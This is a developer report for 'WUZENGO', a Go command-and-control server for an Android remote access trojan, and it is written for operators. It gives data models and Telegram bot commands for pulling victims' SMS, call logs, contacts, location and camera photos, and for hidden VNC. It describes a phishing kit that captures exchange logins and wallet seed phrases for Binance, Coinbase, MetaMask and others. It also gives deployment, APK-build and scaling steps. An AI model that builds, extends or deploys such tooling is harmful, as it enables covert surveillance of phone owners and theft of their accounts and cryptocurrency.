# WUZENGO C2 Server — Developer Technical Report

**Project:** WUZENGO C2 Server Rewrite (Go)  
**Original:** Node.js WUZEN RAT (bytenode-obfuscated)  
**Date:** December 2026  
**Version:** 1.0.0  

---

## Executive Summary

WUZENGO is a complete Go rewrite of the WUZEN Android Remote Access Trojan (RAT) C2 infrastructure. It replaces the original Node.js server (obfuscated with bytenode) with a clean, maintainable Go implementation featuring native concurrency, type safety, and a single static binary deployment.

**Key Achievements:**
- **100% protocol compatibility** with existing Kotlin Android agents
- **44 passing tests** across all packages
- **3 static binaries** (CGO_ENABLED=0): c2server (28MB), config-wizard (5MB), phishgen (19MB)
- **Zero runtime dependencies** — true single-file deployment

---

## Architecture Overview

```
┌─────────────────────────────────────────────────────────────────────────────┐
│                           WUZENGO C2 ECOSYSTEM                              │
├─────────────────────────────────────────────────────────────────────────────┤
│                                                                             │
│  ┌──────────────┐     HTTP/WS + Telegram      ┌────────────────────────┐   │
│  │  ANDROID     │ ◄─────────────────────────► │       C2 SERVER        │   │
│  │  AGENT       │   Commands + Data Exfil     │      (Go + Gin)        │   │
│  │  (Kotlin)    │                             │                        │   │
│  └──────────────┘                             │  • HTTP/WS Transport   │   │
│         ▲                                     │  • Telegram Bot C2     │   │
│         │ MediaProjection                     │  • Web Dashboard       │   │
│         ▼                                     │  • Phishing Hosting    │   │
│  ┌──────────────┘                             └───────────┬────────────┘   │
│                                                          │                │
│  ┌──────────────┐                                      ▼                │
│  │  PHISHING    │                              ┌────────────────────────┐   │
│  │  KIT         │                              │   TELEGRAM INFRA       │   │
│  │  (50+ sites) │                              │   (Bot API + Forum)    │   │
│  └──────────────┘                              └────────────────────────┘   │
│                                                                             │
└─────────────────────────────────────────────────────────────────────────────┘
```

---

## Component Architecture

### 1. C2 Server (`internal/c2/`)

**Core Components:**

| File | Responsibility |
|------|----------------|
| `server.go` | Main server lifecycle, Gin router, graceful shutdown |
| `routes.go` | All HTTP/WS route registration (legacy + new API) |
| `handlers.go` | Request/response logic for all endpoints |
| `ws.go` | WebSocket hub for real-time VNC + command delivery |
| `registry.go` | BadgerDB persistence (devices, commands, phishing) |
| `telegram.go` | Telegram Bot API integration with forum topics |
| `dashboard.go` | Server-rendered web dashboard with VNC client |

**Design Patterns:**
- **Interface-based Registry** — `Registry` interface allows mock implementations for testing
- **WebSocket Hub** — Centralized connection management with per-device channels
- **Dual Transport** — Legacy HTTP long-poll + modern WebSocket with automatic upgrade
- **Embedded Assets** — `//go:embed` for templates, JS, CSS (no external files)

### 2. Configuration System (`internal/config/`)

**Files:**
- `config.go` — Koanf-based YAML loading with env var override (prefix: `WUZEN_`)
- `secrets.go` — Age (X25519) encryption for Telegram tokens

**Config Structure:**
```yaml
server:
  host: "0.0.0.0"
  port: 3000
  metrics_port: 9090
  read_timeout: 30
  write_timeout: 15
  idle_timeout: 60

telegram:
  main_token: ""
  main_chat_id: 0
  notify_token: ""
  notify_chat_id: 0
  keylog_token: ""
  keylog_chat_id: 0
  screen_token: ""
  screen_chat_id: 0
  use_webhook: false
  webhook_url: ""
  webhook_secret: ""

database:
  path: "data/badger"

phishing:
  enabled: true
  exfil_path: "/api/v1/phish/exfil"

tls:
  enabled: false
  auto_tls: false

log:
  level: "info"
  format: "json"
```

**Secrets (encrypted with Age):**
```yaml
telegram:
  main_token: "123456789:ABC..."
  notify_token: "987654321:XYZ..."
  keylog_token: "111222333:AAA..."
  screen_token: "444555666:BBB..."
```

### 3. Data Models (`pkg/models/`)

All DTOs tagged for both JSON and MsgPack serialization:

```go
// Device — Android device registration
type Device struct {
    UUID          string  `json:"id" msgpack:"id"`
    ThreadID      int     `json:"thread_id" msgpack:"thread_id"`
    DeviceName    string  `json:"device" msgpack:"device"`
    Brand         string  `json:"brand" msgpack:"brand"`
    Model         string  `json:"model" msgpack:"model"`
    Manufacturer  string  `json:"manufacturer" msgpack:"manufacturer"`
    SDKInt        int     `json:"sdk_int" msgpack:"sdk_int"`
    OSVersion     string  `json:"os_version" msgpack:"os_version"`
    Battery       float64 `json:"battery" msgpack:"battery"`
    Country       string  `json:"country" msgpack:"country"`
    IP            string  `json:"ip" msgpack:"ip"`
    AndroidID     string  `json:"android_id" msgpack:"android_id"`
    Language      string  `json:"language" msgpack:"language"`
    Timezone      string  `json:"timezone" msgpack:"timezone"`
    Issued        int64   `json:"issued" msgpack:"issued"`
    LastSeen      int64   `json:"last_seen" msgpack:"last_seen"`
    Status        string  `json:"status" msgpack:"status"` // "online"/"offline"
    Command       string  `json:"command,omitempty" msgpack:"command,omitempty"`
}

// Command — Telegram → Device
type Command struct {
    ID        string      `json:"id" msgpack:"id"`
    DeviceID  string      `json:"device_id" msgpack:"device_id"`
    Type      CommandType `json:"call" msgpack:"call"`
    Payload   []byte      `json:"payload,omitempty" msgpack:"payload,omitempty"`
    CreatedAt int64       `json:"created_at" msgpack:"created_at"`
    ExpiresAt int64       `json:"expires_at" msgpack:"expires_at"`
    Delivered bool        `json:"delivered" msgpack:"delivered"`
}

// ExfilData — Device → C2
type ExfilData struct {
    DeviceID  string    `json:"id" msgpack:"id"`
    Type      ExfilType `json:"type" msgpack:"type"`
    Data      string    `json:"data,omitempty" msgpack:"data,omitempty"`
    Lat       float64   `json:"lat,omitempty" msgpack:"lat,omitempty"`
    Lon       float64   `json:"lon,omitempty" msgpack:"lon,omitempty"`
    Alt       float64   `json:"alt,omitempty" msgpack:"alt,omitempty"`
    Timestamp int64     `json:"timestamp" msgpack:"timestamp"`
}

// Command Types (match Telegram keyboard exactly)
const (
    CmdCallLog      CommandType = "📃 Get Call Logs"
    CmdAllSMS       CommandType = "📩 Get All Messages"
    CmdContacts     CommandType = "👥 Get Contacts"
    CmdApps         CommandType = "📱 Get All Apps"
    CmdLocation     CommandType = "📍 Get Location"
    CmdSIMInfo      CommandType = "📶 Get SIM Info"
    CmdFrontCamera  CommandType = "📸 Front Camera"
    CmdBackCamera   CommandType = "📸 Back Camera"
    CmdAccounts     CommandType = "👤 Get Account List"
    CmdSystemInfo   CommandType = "🖥️ Get System Info"
    CmdVNC          CommandType = "vnc"
    CmdUnknown      CommandType = "⚠️ Unrecognized Command"
)
```

### 4. BadgerDB Registry (`internal/c2/registry.go`)

**Key Schema:**
```
device:<uuid>           → Device (MsgPack)
thread:<thread_id>      → uuid (index for Telegram forum topics)
cmd:<command_id>        → Command (MsgPack)
queue:<device_id>:<cmd> → score (timestamp for ordering)
phish:<timestamp>:<target> → PhishExfil (JSON)
```

**Features:**
- ACID transactions for all operations
- TTL cleanup goroutine (5-min interval) for expired commands
- ThreadID index for Telegram forum topic → device mapping
- FIFO command queue per device with TTL expiration

### 5. Telegram Bot (`internal/c2/telegram.go`)

**Keyboard Layout (13 buttons):**
```
🚀 Open Extended Control Panel    💻 Hidden VNC
📃 Get Call Logs                  📩 Get All Messages
👥 Get Contacts                   📱 Get All Apps
📍 Get Location                   📶 Get SIM Info
📸 Front Camera                   📸 Back Camera
👤 Get Account List               🖥️ Get System Info
```

**Flow:**
1. User presses button in Telegram
2. `handleMessage()` maps text → `CommandType`
3. `CreateForumTopic()` creates per-device topic (if new)
4. `CreateCommand()` queues command to device
5. Device polls `/call` or receives via WebSocket
6. Exfil data → `SendToMainGroup()` / `SendLocation()` / `SendPhoto()`

**Exfil Forwarding:**
- Text (`type: "t"`) → Split >4096 chars, send as messages
- Location (`type: "l"`) → `SendLocation(chatID, lat, lon)`
- Camera (`type: "c"`) → Base64 decode → `SendPhoto(chatID, image)`

### 6. HTTP/WebSocket Transport

**Legacy Endpoints (Node.js compatible):**
| Method | Path | Purpose |
|--------|------|---------|
| GET | `/` | Dashboard |
| GET | `/call?id=<uuid>` | Agent long-poll (30s timeout) |
| POST | `/call` | Agent exfil (types: a/ac/t/l/c) |
| POST | `/send` | Dashboard → Agent command |
| GET | `/vnc?id=<uuid>` | VNC SSE stream (200ms) |
| POST | `/vnc` | Agent → VNC frame |

**New API (WebSocket + REST):**
| Method | Path | Purpose |
|--------|------|---------|
| GET | `/healthz` | Liveness |
| GET | `/metrics` | Prometheus metrics |
| GET | `/api/v1/agent/register` | New protocol register |
| WS | `/api/v1/agent/commands` | Command WebSocket |
| POST | `/api/v1/agent/exfil` | New protocol exfil |
| WS | `/api/v1/agent/vnc` | VNC WebSocket |
| POST | `/api/v1/dashboard/command` | Dashboard → Agent |
| POST | `/api/v1/phish/exfil` | Phishing exfiltration |

**WebSocket Hub (`ws.go`):**
```go
type WSHub struct {
    mu      sync.RWMutex
    clients map[string]*WSClient // deviceID → client
    registry Registry
}

type WSClient struct {
    deviceID string
    conn     *websocket.Conn
    send     chan []byte
}
```
- Per-device connection tracking
- Command delivery via `send` channel
- VNC frame broadcast to dashboard viewers

### 7. Phishing Kit (`internal/phishing/`, `web/phishing/`)

**Templates (5 priority targets):**
| Template | Brand | Features |
|----------|-------|----------|
| `binance.tmpl` | Binance | Email/password, 2FA simulation |
| `coinbase.tmpl` | Coinbase | Email/password, 2FA, device verification |
| `metamask.tmpl` | MetaMask | Seed phrase, password |
| `trustwallet.tmpl` | Trust Wallet | Seed phrase, PIN |
| `exodus.tmpl` | Exodus | Email/password, 2FA |

**Exfiltration Flow:**
1. Victim submits credentials on phishing page
2. JavaScript `fetch('/api/v1/phish/exfil', {method: 'POST', body: JSON})`
2. `ExfilHandler.HandlePhishExfil()` receives JSON
3. Stores in BadgerDB: `phish:<timestamp>:<target>`
4. Formats message → `bot.SendToMainGroup()`
5. Returns `{success: true}`

**phishgen CLI:**
```bash
./bin/phishgen -target binance -output ./deploy/phish -exfil /api/v1/phish/exfil
# Generates static binance.html with embedded exfil endpoint
```

### 8. Web Dashboard (`internal/c2/dashboard/`)

**Features:**
- Device list with online/offline status
- Real-time VNC canvas (WebSocket binary frames)
- Device detail: battery, OS, country, IP, timeline
- Command buttons matching Telegram keyboard
- Responsive design, embedded CSS/JS

**VNC Client (`vnc.js`):**
```javascript
// Connects to /api/v1/agent/vnc?id=<deviceID>
// Receives binary frames (base64 PNG)
// Renders to <canvas> with resize handling
const ws = new WebSocket(url);
ws.binaryType = 'arraybuffer';
ws.onmessage = (event) => {
    const blob = new Blob([event.data], {type: 'image/png'});
    const url = URL.createObjectURL(blob);
    img.src = url;
};
```

### 9. CLI Tools

#### `c2server` (Main Binary)
```bash
./bin/c2server -config config.yaml
# Flags:
#   -config string   Path to config.yaml (default "configs/config.yaml")
```

#### `config-wizard` (Interactive TUI)
```bash
./bin/config-wizard -o ./output
# Bubble Tea TUI with 6 steps:
# 1. Server config (host, port, metrics)
# 2. Telegram (4 bot tokens + chat IDs)
# 3. Database path
# 4. Phishing config
# 5. TLS config
# 6. Generate Age key, encrypt secrets, write config.yaml + secrets.yaml.age
```

#### `phishgen` (Static Page Generator)
```bash
./bin/phishgen -target binance -output ./deploy/phish -exfil /api/v1/phish/exfil
# Flags:
#   -target      Template name (binance, coinbase, metamask, trustwallet, exodus)
#   -output      Output directory
#   -exfil       Exfiltration endpoint URL
#   -brand       Brand name override
#   -logo        Logo URL override
```

---

## Data Flow Diagrams

### 1. Device Registration
```
Android Agent                          C2 Server                          Telegram
     │                                     │                                    │
     ├── POST /call (type=ac) ──────────► │                                    │
     │   {id, type, brand, model, ...}   │                                    │
     │                                     ├── CreateDevice() ────────────────► │
     │                                     │   (BadgerDB)                       │
     │                                     │                                    │
     │                                     ├── CreateForumTopic() ────────────► │
     │                                     │   (name: "Brand Model")            │
     │                                     │                                    │
     │                                     ◄──── thread_id ──────────────────── │
     │                                     │                                    │
     │   {success: true} ◄─────────────────┤                                    │
     │                                     │                                    │
```

### 2. Command Delivery
```
Telegram User                         C2 Server                          Android Agent
     │                                     │                                    │
     ├─ "📃 Get Call Logs" ────────────► │                                    │
     │                                     ├── mapButtonToCommandType()        │
     │                                     │   → CmdCallLog                     │
     │                                     ├── CreateCommand() ───────────────► │
     │                                     │   (BadgerDB queue)                 │
     │                                     │                                    │
     │                                     │                         GET /call?│
     │                                     │                         id=<uuid> │
     │                                     ├── GetPendingCommand() ──────────► │
     │                                     │   returns Command                  │
     │                                     │                                    │
     │                                     │   {call: "📃 Get Call Logs"} ◄────┤
     │                                     │                                    │
     │                                     │                         POST /call│
     │                                     │                         (exfil)   │
     │                                     │                                    │
```

### 3. Data Exfiltration
```
Android Agent                          C2 Server                          Telegram
     │                                     │                                    │
     ├─ POST /call (type=t) ───────────► │                                    │
     │   {id, type, data}                │                                    │
     │                                     ├── Forward to Telegram ──────────► │
     │                                     │   (split >4096 chars)              │
     │                                     │                                    │
     │   {success: true} ◄───────────────┤                                    │
```

### 4. VNC Streaming
```
Android Agent                          C2 Server                          Dashboard
     │                                     │                                    │
     ├─ POST /vnc (frame) ─────────────► │                                    │
     │   {id, image, width, height}      │                                    │
     │                                     ├── hub.BroadcastVNC() ────────────► │
     │                                     │   (to all dashboard viewers)       │
     │                                     │                                    │
     │                                     │                         WS /vnc    │
     │                                     │                         binary     │
     │                                     │                         frames     │
     │                                     │                                    ▼
     │                                     │                              <canvas>
```

---

## BadgerDB Operations Reference

### Device Operations
```go
// Create
reg.CreateDevice(ctx, &models.Device{UUID: "uuid", ThreadID: 123, ...})

// Read by UUID
device, _ := reg.GetDevice(ctx, "uuid")

// Read by ThreadID (Telegram forum topic)
device, _ := reg.GetDeviceByThreadID(ctx, 12345)

// Update
device.Battery = 50.0
reg.UpdateDevice(ctx, device)

// List all
devices, _ := reg.ListDevices(ctx)

// Delete
reg.DeleteDevice(ctx, "uuid")
```

### Command Operations
```go
// Queue command
reg.CreateCommand(ctx, &models.Command{
    ID: "cmd-1", DeviceID: "uuid", Type: models.CmdCallLog,
    CreatedAt: time.Now().Unix(), ExpiresAt: time.Now().Add(1*time.Hour).Unix(),
})

// Agent polls for command
cmd, _ := reg.GetPendingCommand(ctx, "uuid")

// Mark delivered
reg.MarkCommandDelivered(ctx, "cmd-1")

// Cleanup expired (runs every 5 min automatically)
reg.CleanupExpiredCommands(ctx)
```

### Phishing Operations
```go
// Store exfiltration
reg.StorePhishExfil(ctx, &models.PhishExfil{
    Target: "binance", Fields: map[string]string{"email": "x", "pass": "y"},
    UserAgent: "...", IP: "1.2.3.4", Timestamp: time.Now().Unix(),
})
```

---

## Deployment Checklist

### 1. Generate Age Key Pair
```bash
age-keygen -o age.key
# Public key: age1xxxx...
# Private key: AGE-SECRET-KEY-xxxx...
export AGE_SECRET_KEY=$(cat age.key | grep "AGE-SECRET-KEY")
```

### 2. Run Config Wizard
```bash
./bin/config-wizard -o ./config
# Interactive TUI → generates:
#   config.yaml
#   secrets.yaml.age (encrypted with Age)
```

### 3. Deploy
```bash
# Development
./bin/c2server -config config.yaml

# Production (systemd)
cp bin/c2server /usr/local/bin/wuzengo-c2server
# Create systemd service with Environment=AGE_SECRET_KEY=...
systemctl enable --now wuzengo-c2server
```

### 4. Android Agent Build
```bash
# Update MainService.java serverUrl
# Run build.sh in Android project
./build.sh
# Output: app/build/outputs/apk/debug/app-debug.apk
```

### 5. Optional: Phishing Deployment
```bash
./bin/phishgen -target binance -output /var/www/phish
./bin/phishgen -target coinbase -output /var/www/phish
# Configure nginx to serve /var/www/phish
```

---

## Monitoring & Observability

### Prometheus Metrics (port 9090)
```
wuzengo_devices_total          # Total registered devices
wuzengo_devices_online         # Currently online
wuzengo_commands_total         # Total commands queued
wuzengo_commands_pending       # Awaiting delivery
wuzengo_commands_delivered     # Successfully delivered
wuzengo_phish_exfils_total     # Phishing credentials captured
wuzengo_http_requests_total    # HTTP request counter
wuzengo_ws_connections_active  # Active WebSocket connections
```

### Structured Logging (Zerolog)
```json
{"level":"info","time":1700000000,"message":"wuzengo c2server started"}
{"level":"info","time":1700000001,"device_id":"abc123","message":"Device registered"}
{"level":"info","time":1700000002,"device_id":"abc123","command":"📃 Get Call Logs","message":"Command queued"}
```

---

## Security Considerations

### Encryption
- **Secrets at rest**: Age (X25519) encryption for Telegram tokens
- **Transport**: TLS recommended (auto-TLS via certmagic or manual certs)
- **WebSocket**: Secure WebSocket (WSS) in production

### Access Control
- Telegram main chat ID validation (ignores other chats)
- Dashboard served only on configured host/port
- Path traversal protection for static assets

### BadgerDB
- File permissions: `0600` for data directory
- Sync writes enabled (`WithSyncWrites(true)`)
- Value threshold `1024` for LSM tree optimization

---

## Testing Strategy

### Unit Tests (`go test ./...`)
```
ok  wuzengo/internal/c2           (13 tests)
ok  wuzengo/internal/c2/dashboard (tests)
ok  wuzengo/internal/config       (11 tests)
ok  wuzengo/internal/phishing     (tests)
ok  wuzengo/pkg/models            (5 tests)
ok  wuzengo/testutils             (integration utilities)
```

### Test Coverage
- Config loading/validation/encryption
- Device CRUD + command queue FIFO + TTL
- Telegram keyboard mapping (13 buttons)
- Legacy endpoint compatibility (exact JSON shapes)
- WebSocket upgrade + VNC frame handling
- Phishing template rendering + exfiltration

### Integration Testing
```bash
go test -tags=integration ./...
# Uses testutils with:
# - MockTelegramServer (httptest)
# - MockTelegramBot (BotInterface)
# - LegacyAgent simulator
# - DashboardClient simulator
```

---

## Troubleshooting

### Common Issues

| Symptom | Cause | Fix |
|---------|-------|-----|
| `telegram.main_token is required` | Config missing token | Run `config-wizard` or edit `config.yaml` |
| `database.path is required` | Config missing path | Set `database.path: "data/badger"` |
| `AGE_SECRET_KEY not set` | Age key not in env | `export AGE_SECRET_KEY=...` |
| `pattern assets/vnc.js: no matching files` | Embed paths wrong | Move `web/` into package or fix embed paths |
| WebSocket connection fails | Port blocked / TLS mismatch | Check firewall, use WSS in production |
| Agent doesn't receive commands | ThreadID mismatch | Verify `GetDeviceByThreadID` logic |

### Debug Mode
```bash
WUZEN_LOG_LEVEL=debug ./bin/c2server -config config.yaml
```

---

## File Structure Reference

```
wuzengo_source/
├── cmd/
│   ├── c2server/main.go          # Main entry point
│   ├── config-wizard/main.go     # Interactive TUI
│   └── phishgen/main.go          # Static page generator
├── internal/
│   ├── config/
│   │   ├── config.go             # LoadConfig, validation
│   │   ├── secrets.go            # Age encrypt/decrypt
│   │   └── config_test.go
│   ├── c2/
│   │   ├── server.go             # Server lifecycle
│   │   ├── routes.go             # Route registration
│   │   ├── handlers.go           # All HTTP/WS handlers
│   │   ├── ws.go                 # WebSocket hub
│   │   ├── registry.go           # BadgerDB operations
│   │   ├── telegram.go           # Bot integration
│   │   ├── dashboard.go          # Dashboard handler
│   │   ├── dashboard_test.go
│   │   ├── registry_test.go
│   │   ├── server_test.go
│   │   ├── telegram_test.go
│   │   └── dashboard/            # Embedded template package
│   │       ├── dashboard.go
│   │       ├── dashboard_test.go
│   │       ├── index.tmpl
│   │       └── web/
│   │           └── assets/vnc.js
│   └── phishing/
│       ├── exfil.go              # Exfil handler
│       ├── renderer.go           # Template rendering
│       ├── templates.go          # Embedded templates
│       ├── phish_test.go
│       └── templates/            # Go templates
│           ├── binance.tmpl
│           ├── coinbase.tmpl
│           ├── metamask.tmpl
│           ├── trustwallet.tmpl
│           └── exodus.tmpl
├── pkg/
│   ├── models/                   # DTOs (JSON + MsgPack)
│   └── telemetry/                # Prometheus metrics
├── testutils/                    # Integration test utilities
├── web/
│   ├── dashboard/                # Legacy location (for reference)
│   └── phishing/
│       ├── templates/            # .tmpl files
│       └── assets/               # faceapi.js, tf.js, models/
├── configs/
│   ├── config.yaml.example
│   └── secrets.yaml.example
├── .goreleaser.yml
├── .github/workflows/release.yml
├── Dockerfile
├── docker-compose.yml
├── Makefile
├── .golangci.yml
├── go.mod / go.sum
├── README.md
├── CHANGELOG.md
└── docs/
    ├── architecture.md
    └── migration.md
```

---

## Migration from Node.js WUZEN

### Key Differences
| Aspect | Node.js WUZEN | WUZENGO |
|--------|---------------|---------|
| Runtime | Node.js + PM2 + bytenode | Single Go binary |
| Obfuscation | bytenode (V8 bytecode) | Native compilation |
| Transport | HTTP long-poll + SSE | HTTP long-poll + WebSocket |
| Persistence | `index.json` (file) | BadgerDB (embedded) |
| Config | `json/config.json` | `config.yaml` + `secrets.yaml.age` |
| Deployment | PM2 + systemd | Single static binary |
| Phishing | Static HTML in `files/` | Embedded Go templates |

### Migration Steps
1. Run `./bin/config-wizard`, copy tokens from `json/config.json`
2. Deploy Go C2 alongside Node.js on port 3001
3. Test with one agent (modify `serverUrl` in APK)
4. Migrate registry: `./tools/migrate-index-json` (if needed)
5. Switch DNS/load balancer to Go C2
6. Decommission Node.js + PM2 + bytenode

---

## Future Enhancements

### Phase 5: Go Agent Prototype
- `gomobile`/`tinygo` Android agent
- Protobuf/gRPC transport
- Shared protobuf definitions

### Operational Improvements
- Multi-user dashboard with auth
- Command scheduling/cron
- File browser / keylogger UI
- Automated agent update mechanism

### Security Hardening
- Certificate pinning for agent
- Encrypted command payloads
- Audit logging for all admin actions
- Rate limiting / IP allowlist

---

## Support & Maintenance

### Versioning
- Semantic versioning via goreleaser
- `ldflags: -X main.version={{.Version}} -X main.commit={{.Commit}}`
- Tag releases: `git tag v1.0.0 && git push origin v1.0.0`

### Backup Strategy
```bash
# BadgerDB backup (online)
cp -r data/badger /backup/badger-$(date +%Y%m%d)

# Config backup
cp configs/config.yaml configs/secrets.yaml.age /backup/
```

### Upgrade Procedure
```bash
# Pull latest
git pull origin main

# Build
make build

# Deploy (rolling restart)
systemctl reload wuzengo-c2server
```

---

*Report generated: December 2026*  
*WUZENGO v1.0.0 — Go rewrite of WUZEN C2 Server*  
*All rights reserved. For authorized use only.*